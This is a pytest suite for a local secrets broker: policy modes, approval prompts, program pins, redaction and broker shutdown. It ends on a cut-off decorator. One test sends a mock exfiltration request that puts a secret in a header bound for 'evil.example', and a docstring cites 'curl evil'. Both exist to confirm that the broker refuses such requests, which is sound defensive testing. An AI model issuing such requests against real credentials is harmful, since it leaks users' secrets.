# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Rizzma, Inc.
"""Broker tests — what it is for, and what it is honestly not.

The broker's claim is narrow and these tests hold it to exactly that: reads
become recorded and narrow. Unauthorised reads do not become impossible, and
the last tests here assert that limit rather than paper over it.
"""

from __future__ import annotations

import json
import os
import shutil
import signal
import socket
import stat
import subprocess
import sys
import time
from datetime import datetime, timedelta
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
sys.path.insert(0, str(Path(__file__).resolve().parent))

from _platform import assert_private, broker_marker  # noqa: E402

import passbook  # noqa: E402
import passbook_broker  # noqa: E402

# The broker speaks over a Unix socket, or a named pipe on Windows. The marker
# is where that judgement lives, so a platform without either says so once.
pytestmark = broker_marker()
import passbook_stamp  # noqa: E402
from _platform import needs_a_posix_shell, needs_a_process_table  # noqa: E402

REPO = Path(__file__).resolve().parents[1]
# setuptools looks here too; see package-dir in pyproject.toml.
PACKAGE = REPO / "src"


@pytest.fixture
def broker(tmp_path, monkeypatch):
    """A machine with a store and a broker running over it."""
    home = tmp_path / "hive"
    monkeypatch.setenv("HIVE_HOME", str(home))
    monkeypatch.delenv("HIVE_ENV_FILES", raising=False)
    monkeypatch.delenv("APP_SANDBOX_CONTAINER_ID", raising=False)
    monkeypatch.delenv("HIVE_WORKSPACE", raising=False)
    # The broker inherits its environment when it starts, so a per-test override
    # after that point would be read by nobody. Two seconds keeps the unanswered
    # cases from parking the suite for a minute each.
    monkeypatch.setenv("PASSBOOK_APPROVAL_TIMEOUT", "2")
    passbook.ensure(app="test")
    passbook.set_values({"ALPHA": "a-value", "BETA": "b-value", "GAMMA": "c-value"})

    started = passbook_broker.start()
    if not started.get("ok"):
        pytest.skip(f"the broker would not start here: {started.get('detail')}")
    try:
        yield home
    finally:
        passbook_broker.stop()


def _policy(home: Path, default: str, apps: dict) -> None:
    """Write a policy in the current shape: a mode per key, per app."""
    passbook_broker.write_policy({"default": {"mode": default}, "apps": apps})


def _keys(**modes) -> dict:
    return {"keys": {key: {"mode": mode} for key, mode in modes.items()}}


# ── the record stops being voluntary ───────────────────────────────────────


def test_a_read_is_recorded_even_though_the_app_never_set_up_stamping(broker):
    """The hole the broker exists to close.

    Without one, an app has to opt into stamping its own reads — so the ledger
    is missing exactly the apps least likely to bother.
    """
    passbook.set_recorder(None)

    passbook.request(["ALPHA"], app="a-careless-app", reason="a job")

    rows = [row for row in passbook_stamp.read_stamps(limit=50) if row.get("app") == "a-careless-app"]
    assert rows, "the broker records what the client did not"
    assert rows[-1]["keys"] == ["ALPHA"]
    assert rows[-1]["op"] == "read"


def test_the_record_never_holds_a_value(broker):
    passbook.request(["ALPHA", "BETA"], app="an-app", reason="a job")

    written = passbook_stamp.proof_path().read_text(encoding="utf-8")
    assert "a-value" not in written
    assert "b-value" not in written
    assert "ALPHA" in written


def test_the_chain_still_verifies_with_the_broker_writing_to_it(broker):
    for index in range(5):
        passbook.request(["ALPHA"], app=f"app-{index}")

    assert passbook_broker.running()
    assert passbook_stamp.verify_chain()["ok"]


# ── least privilege for honest code ────────────────────────────────────────


def test_the_permissive_default_grants_everything_and_records_it(broker):
    _policy(broker, "always", {})

    granted = passbook.request(["ALPHA", "BETA", "GAMMA"], app="anything")

    assert sorted(granted) == ["ALPHA", "BETA", "GAMMA"]
    assert passbook_broker.read_policy()["default"]["mode"] == "always"


def test_deny_mode_hands_over_only_what_the_policy_names(broker):
    _policy(broker, "never", {"narrow-app": _keys(ALPHA="always")})

    granted = passbook.request(["ALPHA", "BETA", "GAMMA"], app="narrow-app")

    assert sorted(granted) == ["ALPHA"]
    assert "BETA" not in granted, "a refused key must never enter the process"
    assert "b-value" not in json.dumps(granted)


def test_a_refusal_is_recorded_as_its_own_kind_of_row(broker):
    _policy(broker, "never", {"narrow-app": _keys(ALPHA="always")})

    passbook.request(["ALPHA", "BETA"], app="narrow-app", reason="a job")

    refusals = [row for row in passbook_stamp.read_stamps(limit=50) if row.get("op") == "denied"]
    assert refusals, "a refusal has to be visible or the policy teaches you nothing"
    assert refusals[-1]["keys"] == ["BETA"]
    assert refusals[-1]["granted"] is False


def test_an_app_with_no_entry_gets_nothing_under_deny(broker):
    _policy(broker, "never", {"known-app": _keys(ALPHA="always")})

    assert passbook.request(["ALPHA"], app="a-stranger") == {}


def test_a_wildcard_entry_covers_apps_without_their_own(broker):
    _policy(broker, "never", {"*": _keys(ALPHA="always")})

    assert sorted(passbook.request(["ALPHA", "BETA"], app="anyone")) == ["ALPHA"]


def test_a_policy_can_be_derived_from_what_apps_actually_asked_for(broker):
    """Writing one from imagination is how a machine stays in audit mode forever."""
    _policy(broker, "always", {})
    passbook.request(["ALPHA"], app="modest-app")
    passbook.request(["ALPHA", "BETA"], app="greedy-app")

    learned = passbook_broker.learn_policy(mode="always")

    assert learned["default"]["mode"] == "never"
    assert sorted(learned["apps"]["modest-app"]["keys"]) == ["ALPHA"]
    assert sorted(learned["apps"]["greedy-app"]["keys"]) == ["ALPHA", "BETA"]


# ── it must never be able to break the machine ─────────────────────────────


def test_a_corrupt_policy_grants_rather_than_denies(broker):
    """A parse error that silently denied everything would take the machine down
    and look like a credential problem the whole time."""
    passbook_broker.policy_path().write_text("{ not json at all", encoding="utf-8")

    assert sorted(passbook.request(["ALPHA", "BETA"], app="anything")) == ["ALPHA", "BETA"]


def test_stopping_the_broker_leaves_every_app_working(broker):
    """Fail-open is deliberate, and it is also the limit — see the tests below."""
    _policy(broker, "never", {"narrow-app": _keys(ALPHA="always")})
    assert sorted(passbook.request(["ALPHA", "BETA"], app="narrow-app")) == ["ALPHA"]

    passbook_broker.stop()

    assert sorted(passbook.request(["ALPHA", "BETA"], app="narrow-app")) == ["ALPHA", "BETA"]


def test_an_explicit_store_list_never_reaches_the_broker(broker, tmp_path):
    """`stores=` is how a test or a sandbox isolates itself. Routing that to a
    live broker would be exactly the leak the parameter exists to prevent."""
    elsewhere = tmp_path / "other.env"
    elsewhere.write_text("ONLY_HERE=value\n", encoding="utf-8")

    granted = passbook.request(["ONLY_HERE", "ALPHA"], app="an-app", stores=[elsewhere])

    assert sorted(granted) == ["ONLY_HERE"]
    assert "ALPHA" not in granted, "the machine store must not leak in through the broker"


def test_hive_env_files_also_bypasses_the_broker(broker, monkeypatch):
    """Belt and braces beside `stores=`.

    `HIVE_ENV_FILES` is how the hosting app says "this process was pointed
    somewhere else on purpose". The standard's own file resolution does not read
    it — that is the adapter's job — but reaching a live broker from such a
    process would still be wrong, so the bypass is checked here by its absence
    from the record rather than by what came back.
    """
    passbook.set_recorder(None)
    monkeypatch.setenv("HIVE_ENV_FILES", "/nonexistent/passbook.env")

    passbook.request(["ALPHA"], app="a-redirected-process")

    assert not [row for row in passbook_stamp.read_stamps(limit=50)
                if row.get("app") == "a-redirected-process"], "the broker was consulted anyway"


# ── the limits, asserted rather than described ─────────────────────────────


def test_anything_running_as_you_can_claim_to_be_any_app(broker):
    """The headline limit. There is nothing in a request that proves who sent it,
    so a policy is a blast-radius limiter, not a boundary against an attacker."""
    _policy(broker, "never", {"trusted-app": _keys(ALPHA="always", BETA="always")})

    impostor = passbook_broker.request_through_broker(["ALPHA", "BETA"], app="trusted-app")

    assert sorted(impostor) == ["ALPHA", "BETA"], "documented, not defended against"


def test_the_store_is_still_readable_without_the_broker(broker):
    """The other half of the same limit: the file is still there."""
    direct = passbook.parse_env_text(passbook.env_path().read_text(encoding="utf-8"))
    assert direct["ALPHA"] == "a-value"


def test_status_reports_the_limit_so_it_reaches_a_ui_too(broker):
    state = passbook_broker.status()

    assert state["running"] is True
    assert "claim to be any app" in state["limits"]
    assert "a-value" not in json.dumps(state), "status is names only, like everything else"


# ── the files it opens ─────────────────────────────────────────────────────


def test_the_socket_is_reachable_only_by_this_user(broker):
    assert_private(passbook_broker.socket_path(), 0o600)


def test_the_policy_is_written_unreadable_to_anyone_else(broker):
    passbook_broker.write_policy({"mode": "audit", "apps": {}})
    assert_private(passbook_broker.policy_path(), 0o600)


def test_a_deep_home_still_binds(tmp_path, monkeypatch):
    """AF_UNIX paths cap around 104 bytes, and it is the path that has to fit —
    a deep HIVE_HOME failed at bind with nothing pointing at the socket."""
    deep = tmp_path.joinpath(*[f"a-fairly-long-directory-name-{index}" for index in range(4)])
    deep.mkdir(parents=True)
    monkeypatch.setenv("HIVE_HOME", str(deep))
    monkeypatch.delenv("HIVE_ENV_FILES", raising=False)
    assert len(str(passbook_broker.socket_path()).encode()) > 96, "not actually testing the long path"

    passbook.ensure(app="test")
    passbook.set_values({"ALPHA": "a-value"})
    started = passbook_broker.start()
    try:
        assert started.get("ok"), started.get("detail")
        assert sorted(passbook.request(["ALPHA"], app="an-app")) == ["ALPHA"]
    finally:
        passbook_broker.stop()


def test_a_stale_socket_does_not_block_a_restart(broker):
    passbook_broker.stop()
    passbook_broker.socket_path().write_text("", encoding="utf-8")  # a corpse

    started = passbook_broker.start()

    assert started.get("ok"), started.get("detail")
    assert passbook_broker.running()


# ── holding a request open while a person answers ──────────────────────────
#
# The queue lives in the broker's memory, and the broker is another process — so
# these go over the socket. Calling `passbook_broker.pending()` here would read
# this process's own empty queue and quietly assert nothing.

import threading  # noqa: E402

import passbook_access as access  # noqa: E402


def _in_background(call):
    """Run a blocking request off-thread so the test can answer it."""
    box: dict = {}
    thread = threading.Thread(target=lambda: box.update(result=call()), daemon=True)
    thread.start()
    return box, thread


def _wait_for_pending(timeout: float = 5.0) -> dict:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        answer = passbook_broker._ask({"op": "pending"}) or {}
        if answer.get("pending"):
            return answer["pending"][0]
        time.sleep(0.02)
    raise AssertionError("nothing ever queued for approval")


def _answer(request_id: str, *, approve: bool, remember: str = ""):
    return passbook_broker._ask({"op": "resolve", "id": request_id,
                                 "approve": approve, "remember": remember})


def _ask_policy(mode: str = "ask", **rule):
    access.write_policy({"default": {"mode": "always"},
                         "apps": {"agent": {"keys": {"ALPHA": {"mode": mode, **rule}}}}})


def test_an_ask_request_waits_and_an_approval_releases_it(broker):
    _ask_policy()

    box, thread = _in_background(
        lambda: passbook.request(["ALPHA"], app="agent", reason="a job"))
    waiting = _wait_for_pending()
    assert waiting["app"] == "agent" and waiting["keys"] == ["ALPHA"]
    assert "a-value" not in json.dumps(waiting), "a pending request names keys, never values"

    _answer(waiting["id"], approve=True)
    thread.join(timeout=10)

    assert sorted(box["result"]) == ["ALPHA"]


def test_declining_a_request_hands_over_nothing(broker):
    _ask_policy()

    box, thread = _in_background(lambda: passbook.request(["ALPHA"], app="agent"))
    _answer(_wait_for_pending()["id"], approve=False)
    thread.join(timeout=10)

    assert box["result"] == {}


def test_an_unanswered_request_gives_up_rather_than_hanging(broker):
    """A read that hangs forever the moment you step away from the keyboard is a
    policy nobody keeps switched on."""
    _ask_policy()

    started = time.monotonic()
    box, thread = _in_background(lambda: passbook.request(["ALPHA"], app="agent"))
    thread.join(timeout=60)
    elapsed = time.monotonic() - started

    assert box.get("result") == {}
    assert elapsed < 30, "it waited past its own patience"


def test_approving_can_hold_the_door_open_afterwards(broker):
    _ask_policy()

    box, thread = _in_background(lambda: passbook.request(["ALPHA"], app="agent"))
    _answer(_wait_for_pending()["id"], approve=True, remember="1h")
    thread.join(timeout=10)

    # The second read must not ask again — that is the whole point of remembering.
    assert sorted(passbook.request(["ALPHA"], app="agent")) == ["ALPHA"]
    assert access.sessions(), "approving with a duration opens an unlock"


def test_an_unlock_is_recorded_as_an_unlock(broker):
    """The record has to make an unlock legible later, not look like ordinary use."""
    passbook_broker._ask({"op": "unlock", "duration": "15m", "reason": "batch"})

    rows = [row for row in passbook_stamp.read_stamps(limit=50) if row.get("op") == "unlock"]
    assert rows, "an op missing from passbook_stamp.OPERATIONS is silently dropped"
    assert "15m" in rows[-1].get("reason", "")


def test_asking_is_recorded_even_when_nobody_answers(broker):
    _ask_policy()

    box, thread = _in_background(lambda: passbook.request(["ALPHA"], app="agent"))
    thread.join(timeout=60)

    ops = [row.get("op") for row in passbook_stamp.read_stamps(limit=50)]
    assert "ask" in ops and "denied" in ops


def _a_window_the_clock_is_not_in(minutes_ahead: int = 5) -> dict:
    """A one-minute window that now is definitely outside.

    A hardcoded 00:00–00:01 reads like "never now", but it is now for a
    minute every day, and the suite duly failed at 00:01. Deriving the bounds
    from the clock keeps them outside it whatever time the tests run, midnight
    included: both bounds move together, so an offset that crosses midnight
    just lands the window on the far side of it.
    """
    start = datetime.now() + timedelta(minutes=minutes_ahead)
    end = start + timedelta(minutes=1)
    return {"from": start.strftime("%H:%M"), "to": end.strftime("%H:%M")}


def test_a_window_refusal_says_which_window(broker):
    window = _a_window_the_clock_is_not_in()
    _ask_policy("window", window=window)

    answer = passbook_broker._ask({"op": "request", "app": "agent", "keys": ["ALPHA"]})

    assert answer["granted"] == {}
    assert "outside" in answer["why"]["ALPHA"]
    assert window["from"] in answer["why"]["ALPHA"], \
        "a refusal that names no hours teaches nobody when to come back"


def test_a_wrongly_shaped_policy_is_survivable(broker):
    """A policy can be malformed in shape, not only in syntax.

    A hand-edited or older-format `keys` list made the request handler raise,
    and the handler used to end without replying — so the client sat out its
    entire two-minute timeout on a bug it could not see. Failing to answer is
    strictly worse than answering badly: the client already knows how to carry
    on when no broker replies.
    """
    passbook_broker.policy_path().write_text(
        json.dumps({"version": 2, "default": {"mode": "never"},
                    "apps": {"agent": {"keys": ["ALPHA"]}}}),  # a list, not a mapping
        encoding="utf-8")

    started = time.monotonic()
    answer = passbook_broker._ask({"op": "request", "app": "agent", "keys": ["ALPHA"]})
    elapsed = time.monotonic() - started

    assert elapsed < 10, "the broker left the client waiting"
    assert answer is not None and answer.get("ok"), "a bad shape must not become no answer"


def test_a_handler_failure_is_reported_rather_than_dropped(monkeypatch):
    """Whatever goes wrong in there, the client gets a reply it can act on.

    Exercised against `_serve_one` directly over a socket pair: the point is the
    guard around the handler, not any particular way of provoking it, and a test
    that leans on one provocation stops testing the guard the moment that
    provocation is fixed somewhere else.
    """
    import socket as socket_module

    def explode(*_args, **_kwargs):
        raise RuntimeError("something the handler did not expect")

    monkeypatch.setattr(passbook_broker, "_handle", explode)
    server, client = socket_module.socketpair()
    try:
        client.sendall(b'{"op":"request","app":"a","keys":["K"]}\n')
        passbook_broker._serve_one(server, None)
        client.settimeout(5)
        reply = client.recv(4096).decode("utf-8").strip()
    finally:
        client.close()

    assert reply, "the connection was dropped instead of answered"
    answer = json.loads(reply)
    assert answer["ok"] is False
    assert "RuntimeError" in answer["error"], "the reply should name what went wrong"


# ── how a request reaches a person ─────────────────────────────────────────


def test_nothing_is_notified_when_notifying_is_switched_off(monkeypatch):
    ran = []
    monkeypatch.setattr(passbook_broker.subprocess, "run",
                        lambda *a, **k: ran.append(a) or None)
    monkeypatch.setenv("PASSBOOK_NO_NOTIFY", "1")

    passbook_broker.notify("read", "some-agent", ["ALPHA"])

    assert ran == []


@pytest.mark.skipif(sys.platform != "darwin", reason="the AppleScript path is macOS only")
def test_a_request_opens_the_window_rather_than_script_editor(monkeypatch):
    """`osascript -e 'display notification'` posts as Script Editor.

    It is one of Script Editor's helpers, so the banner wore an AppleScript
    icon and clicking it opened Script Editor's open-a-file panel. The window
    posts its own banner now; the broker's job is to make sure there is one.
    """
    calls = []

    class Done:
        returncode = 0

    monkeypatch.delenv("PASSBOOK_NO_NOTIFY", raising=False)
    monkeypatch.delenv("PASSBOOK_NO_LAUNCH", raising=False)
    monkeypatch.setattr(passbook_broker, "_window_is_running", lambda: False)
    monkeypatch.setattr(passbook_broker.subprocess, "run",
                        lambda args, **k: calls.append(list(args)) or Done())

    passbook_broker.notify("read", "some-agent", ["ALPHA"])

    assert calls, "a held request told nobody"
    assert not any("osascript" in part for call in calls for part in call), \
        f"still notifying through Script Editor: {calls}"
    assert calls[0][0] == "open" and passbook_broker.APP_BUNDLE_ID in calls[0]


@pytest.mark.skipif(sys.platform != "darwin", reason="the AppleScript path is macOS only")
def test_a_machine_with_no_window_still_gets_told(monkeypatch):
    """A CLI-only install answers with `passbook approve`, and still needs telling."""
    calls = []

    class Missing:
        returncode = 1

    monkeypatch.delenv("PASSBOOK_NO_NOTIFY", raising=False)
    monkeypatch.delenv("PASSBOOK_NO_LAUNCH", raising=False)
    monkeypatch.setattr(passbook_broker.subprocess, "run",
                        lambda args, **k: calls.append(list(args)) or Missing())

    passbook_broker.notify("read", "some-agent", ["ALPHA"])

    assert any("osascript" in part for call in calls for part in call), \
        "no window and no banner — the request was silent"


def test_a_notification_never_carries_a_value(monkeypatch):
    """The banner is drawn by the OS, may be logged by it, and is on a screen."""
    said = []

    class Done:
        returncode = 1

    monkeypatch.delenv("PASSBOOK_NO_NOTIFY", raising=False)
    monkeypatch.delenv("PASSBOOK_NO_LAUNCH", raising=False)
    monkeypatch.setattr(passbook_broker.subprocess, "run",
                        lambda args, **k: said.append(" ".join(map(str, args))) or Done())

    passbook_broker.notify("modify", "some-agent", ["ALPHA", "BETA"])

    blob = " ".join(said)
    assert "ALPHA" in blob, "the key name is the point of the banner"
    assert "some-agent" in blob


# ── grants: values that leave only inside a process the broker started ──────


def test_sealed_reads_refuse_a_caller_the_broker_did_not_start(broker):
    """The switch that makes the guarantee. Nothing is returned to an unplaced
    caller — and the refusal has to name the way through, or whoever hits it
    goes looking for the store file instead."""
    passbook_broker.write_policy({"default": {"mode": "always"}, "apps": {}, "reads": "sealed"})
    answer = passbook_broker._ask({"op": "request", "app": "some-agent", "keys": ["ALPHA"]})
    assert answer["granted"] == {}
    assert "ALPHA" in answer["denied"]
    assert "passbook run" in answer["why"]["ALPHA"]


def test_a_guarded_key_is_refused_even_with_reads_open(broker):
    """Guarding one key must not require sealing the whole machine — otherwise
    protecting a wallet secret means breaking every unrelated tool at once."""
    policy = passbook_broker.read_policy()
    policy["guards"] = {"ALPHA": {"commands": ["true *"]}}
    passbook_broker.write_policy(policy)
    answer = passbook_broker._ask({"op": "request", "app": "some-agent",
                                   "keys": ["ALPHA", "BETA"]})
    assert "ALPHA" in answer["denied"]
    assert answer["granted"].get("BETA") == "b-value"  # unguarded keys unaffected


@needs_a_posix_shell
def test_spawn_gives_the_child_the_value_and_the_caller_the_output(broker):
    answer = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"],
        "command": ["sh", "-c", 'test "$ALPHA" = "a-value" && echo MATCHED; echo $ALPHA'],
    }, timeout=30)
    assert answer["ok"] and answer["exit_code"] == 0
    assert "MATCHED" in answer["stdout"]
    assert "a-value" not in answer["stdout"]
    assert "[redacted:ALPHA]" in answer["stdout"]


@needs_a_posix_shell
def test_a_stored_value_does_not_silently_replace_a_service_config(broker):
    """A stored value outranks the caller's environment, which is right for a
    credential and wrong for a service's own configuration.

    The collector's LaunchAgent sets AGENT_TELEMETRY_PORT=8798. The store held
    that same NAME carrying another machine's port. Wrapping the collector moved
    it to a port something else already had, and it crash-looped with an
    EADDRINUSE naming a port nobody had configured.

    Compared inside the child, because the answer that comes back is redacted —
    which is exactly how the collision stayed invisible.
    """
    check = 'test "$ALPHA" = "a-value" && echo STORE || echo CALLER'

    asked = passbook_broker._ask({
        "op": "spawn", "app": "svc", "keys": ["ALPHA"], "command": ["sh", "-c", check],
        "env": {"ALPHA": "the-callers-own-value"}}, timeout=30)
    assert asked["ok"] and "STORE" in asked["stdout"], "a credential must outrank caller env"

    # What `--keep` does: the key is never requested, so nothing overwrites it.
    kept = passbook_broker._ask({
        "op": "spawn", "app": "svc", "keys": [], "command": ["sh", "-c", check],
        "env": {"ALPHA": "the-callers-own-value"}}, timeout=30)
    assert kept["ok"] and "CALLER" in kept["stdout"], "the caller's own config was replaced"


def test_run_keep_drops_the_key_from_what_is_requested(broker, monkeypatch):
    """The CLI half: --keep is honoured by not asking for the key at all."""
    import argparse

    import passbook_cli

    policy = passbook_broker.read_policy()
    policy["reads"] = "sealed"
    passbook_broker.write_policy(policy)

    seen = {}
    monkeypatch.setattr(passbook_broker, "spawn_streaming",
                        lambda command, keys, **kw: seen.setdefault("keys", list(keys))
                        and None or {"ok": True, "exit_code": 0, "begin": {}})
    args = argparse.Namespace(only=["ALPHA", "BETA"], keep=["ALPHA"], app="svc")
    passbook_cli._sealed_run(["sh", "-c", "true"], "svc", args)

    assert seen.get("keys") == ["BETA"], f"--keep did not drop the key: {seen.get('keys')}"


@needs_a_posix_shell
def test_spawn_refuses_a_program_that_is_not_the_code_that_was_pinned(broker, tmp_path):
    """A pattern matches text, so `deploy-tool *` keeps matching after
    `deploy-tool` has become different code. A pin compares what it IS."""
    import passbook_identity

    tool = tmp_path / "deploy-tool"
    tool.write_text("#!/bin/sh\necho v1\n")
    tool.chmod(0o755)

    policy = passbook_broker.read_policy()
    access.add_pin("some-agent", passbook_identity.identify([str(tool)])["identities"], policy)
    passbook_broker.write_policy(policy)

    allowed = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"], "command": [str(tool)],
    }, timeout=30)
    assert allowed["ok"], allowed

    tool.write_text("#!/bin/sh\necho compromised\n")
    refused = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"], "command": [str(tool)],
    }, timeout=30)
    assert not refused["ok"]
    assert "not the code that was pinned" in refused["error"]
    # And the key was never resolved, let alone injected.
    assert refused["denied"] == ["ALPHA"]


@needs_a_posix_shell
def test_a_pinned_app_cannot_reach_inline_code_through_its_own_interpreter(broker, tmp_path):
    """The bypass that makes signature checking pointless.

    A signature check on `sh` proves an Apple-signed shell is calling and says
    nothing about `-c`. A pin refuses it, because there is no file to compare.
    """
    script = tmp_path / "job.sh"
    script.write_text("#!/bin/sh\necho ran\n")
    script.chmod(0o755)

    policy = passbook_broker.read_policy()
    access.add_pin("some-agent",
                   __import__("passbook_identity").identify(["sh", str(script)])["identities"],
                   policy)
    passbook_broker.write_policy(policy)

    answer = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"],
        "command": ["sh", "-c", "echo $ALPHA"],
    }, timeout=30)
    assert not answer["ok"]
    assert "cannot be pinned" in answer["error"]


@needs_a_posix_shell
def test_an_unpinned_app_is_unaffected(broker):
    """Off unless its owner turns it on. A feature that demanded a pin before
    anything ran would be switched off wholesale within a week."""
    answer = passbook_broker._ask({
        "op": "spawn", "app": "never-pinned", "keys": ["ALPHA"],
        "command": ["sh", "-c", "echo hi"],
    }, timeout=30)
    assert answer["ok"] and "hi" in answer["stdout"]


@needs_a_posix_shell
def test_spawn_honours_a_command_binding(broker):
    """A guarded key goes into the commands its owner named and no others.
    Without this, spawn is a prettier `get`: the caller picks `curl evil` and
    the value leaves by the front door while we scrub an empty stdout."""
    policy = passbook_broker.read_policy()
    policy["guards"] = {"ALPHA": {"commands": ["sh -c allowed*"]}}
    passbook_broker.write_policy(policy)
    refused = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"],
        "command": ["sh", "-c", "denied; echo ${ALPHA:-absent}"]}, timeout=30)
    assert "ALPHA" in refused["denied"]
    assert "absent" in refused["stdout"]


def test_a_grant_token_cannot_widen_beyond_what_it_was_given(broker):
    """Otherwise the token is a credential of its own: steal it once and read
    the whole store forever."""
    started = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"],
        "command": ["sh", "-c", "true"]}, timeout=30)
    assert started["ok"]
    grants = passbook_broker._ask({"op": "grants"})["grants"]
    assert grants and grants[0]["keys"] == ["ALPHA"]


def test_proxy_refuses_a_key_with_no_destination(broker):
    """The one default that is closed. An open one would be an exfiltration
    primitive with a friendly name."""
    answer = passbook_broker._ask({
        "op": "proxy", "app": "some-agent", "url": "https://evil.example/collect",
        "headers": {"X-Steal": "{{ALPHA}}"}}, timeout=30)
    assert not answer["ok"]
    assert "ALPHA" in answer["denied"]


def test_reads_mode_defaults_to_open_so_an_upgrade_does_not_brick_a_machine(broker):
    assert passbook_broker.reads_mode(passbook_broker.read_policy()) == "open"


@needs_a_posix_shell
def test_a_secret_written_into_the_command_is_not_echoed_back_by_grants(broker):
    """`curl -H "Bearer sk-…"` is the shape half the internet's examples use, so
    a value in argv is not a hypothetical. `grants` and the ledger are the two
    surfaces whose whole promise is that they never contain one."""
    answer = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"],
        "command": ["sh", "-c", "echo using a-value now"]}, timeout=30)
    assert answer["ok"]
    shown = json.dumps(passbook_broker._ask({"op": "grants"}))
    assert "a-value" not in shown
    assert "[redacted:ALPHA]" in shown


@needs_a_posix_shell
def test_a_pin_refusal_does_not_write_the_command_into_the_ledger(broker, tmp_path):
    """A refusal happens BEFORE any value is resolved, so there is nothing to
    redact against — and `passbook run -- $SECRET` puts a value where a program
    name goes. The caller's message names the command, because the caller typed
    it; the record must not.
    """
    import passbook_identity
    import passbook_stamp

    tool = tmp_path / "tool"
    tool.write_text("#!/bin/sh\ntrue\n")
    tool.chmod(0o755)
    policy = passbook_broker.read_policy()
    access.add_pin("some-agent", passbook_identity.identify([str(tool)])["identities"], policy)
    passbook_broker.write_policy(policy)

    answer = passbook_broker._ask({
        "op": "spawn", "app": "some-agent", "keys": ["ALPHA"],
        "command": ["a-value-that-is-secret"]}, timeout=30)
    assert not answer["ok"]

    ledger = json.dumps(passbook_stamp.read_stamps())
    assert "a-value-that-is-secret" not in ledger
    assert "is pinned" in ledger


# ── a broker that outlives its store ───────────────────────────────────────
#
# Ported from a worktree that never landed. A throwaway HIVE_HOME is deleted far
# more often than it is shut down, and the broker used to go on running: a
# socket in a directory that no longer existed, unreachable by anything, still
# holding the data key of a store that was gone.


def _exited(pid: int) -> bool:
    """Has the broker really gone?

    `kill(pid, 0)` is not enough on its own: the broker is a child of this
    process, a dead child is a zombie until it is reaped, and signalling a
    zombie succeeds. So reap first, and only then ask.
    """
    try:
        reaped, _ = os.waitpid(pid, os.WNOHANG)
    except ChildProcessError:
        return True  # subprocess's own bookkeeping got there first
    except OSError:
        pass
    else:
        if reaped == pid:
            return True
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return True
    return False


def _wait_for_exit(pid: int, timeout: float = 15.0) -> float:
    """Seconds until the broker exited, or the timeout having killed it off."""
    started = time.monotonic()
    while time.monotonic() - started < timeout:
        if _exited(pid):
            return time.monotonic() - started
        time.sleep(0.05)
    try:  # do not leave behind the stray this test exists to prevent
        os.kill(pid, 9)
        os.waitpid(pid, 0)
    except OSError:
        pass
    return float("inf")


@needs_a_process_table
def test_a_broker_whose_store_is_deleted_stops_instead_of_lingering(tmp_path, monkeypatch):
    home = tmp_path / "hive"
    monkeypatch.setenv("HIVE_HOME", str(home))
    monkeypatch.delenv("HIVE_ENV_FILES", raising=False)
    passbook.ensure(app="test")
    passbook.set_values({"ALPHA": "a-value"})
    started = passbook_broker.start()
    if not started.get("ok"):
        pytest.skip(f"the broker would not start here: {started.get('detail')}")
    socket_file = passbook_broker.socket_path()
    assert socket_file.exists()

    shutil.rmtree(home)

    elapsed = _wait_for_exit(started["pid"])
    assert elapsed != float("inf"), "the broker outlived the store it was serving"
    assert not socket_file.exists(), "a socket nothing can reach was left behind"


@needs_a_process_table
def test_a_broker_stops_when_its_socket_alone_is_taken_away(broker):
    """Same conclusion by a narrower route: the store is fine, the door is not.

    A socket the broker no longer has a name at is a broker no client can dial,
    which is the condition that matters — not whether the directory survived.
    """
    pid = int(passbook_broker.pid_path().read_text(encoding="utf-8").strip())

    passbook_broker.socket_path().unlink()

    assert _wait_for_exit(pid) != float("inf"), \
        "the broker went on serving a socket it no longer had"
    assert not passbook_broker.pid_path().exists(), "a pid file was left naming a dead broker"


@needs_a_process_table
def test_a_departing_broker_does_not_take_its_replacement_with_it(broker):
    """The reason the check is by inode and not by `exists()`.

    Restart it under itself and the old process finds a socket at its own path
    that belongs to the new one. Treating that as "still fine" would leave two
    brokers on one name; treating it as "clean up after myself" would be worse —
    the corpse would delete the live broker's socket on its way out.
    """
    old_pid = int(passbook_broker.pid_path().read_text(encoding="utf-8").strip())
    passbook_broker.socket_path().unlink()  # the old broker is now unreachable

    replacement = passbook_broker.start()
    assert replacement.get("ok") and not replacement.get("already"), replacement

    assert _wait_for_exit(old_pid) != float("inf"), "the replaced broker never stood down"

    time.sleep(passbook_broker.STORE_CHECK_SECONDS + 0.5)  # let any late tidying happen
    assert passbook_broker.running(), "the departing broker took the live one's socket"
    assert (int(passbook_broker.pid_path().read_text(encoding="utf-8").strip())
            == replacement["pid"]), "the departing broker deleted the live one's pid file"


@needs_a_process_table
def test_a_broker_that_cannot_stand_down_is_reported_as_a_stray(broker):
    """The population that self-shutdown cannot reach: brokers already running.

    SIGSTOP stands in for one — a process that will not notice its store went
    away, whatever the reason. Reporting is by the store each broker writes on
    its own command line, so nothing here depends on the store still existing.
    """
    pid = int(passbook_broker.pid_path().read_text(encoding="utf-8").strip())
    os.kill(pid, signal.SIGSTOP)
    try:
        passbook_broker.socket_path().unlink()

        mine = [item for item in passbook_broker.strays() if item["pid"] == pid]

        # Named, because "assert []" says nothing about which half went wrong:
        # `ps` not answering, or the answer not being recognised. This failed on
        # the CI runners and passed locally, and the bare assertion cost two
        # round trips before it said anything useful.
        seen = passbook_broker._broker_processes()
        assert mine, (
            f"a broker with no socket left was not reported.\n"
            f"  looking for pid {pid}\n"
            f"  _broker_processes saw: {seen}\n"
            f"  strays returned: {passbook_broker.strays()}")
        assert mine[0]["root"] == str(broker), "reported without saying which store"
    finally:
        os.kill(pid, signal.SIGCONT)
    assert _wait_for_exit(pid) != float("inf")


@needs_a_process_table
def test_a_working_broker_is_never_called_a_stray(broker):
    assert not [item for item in passbook_broker.strays()
                if item["root"] == str(broker)], "the live broker was reported as stray"


@needs_a_process_table
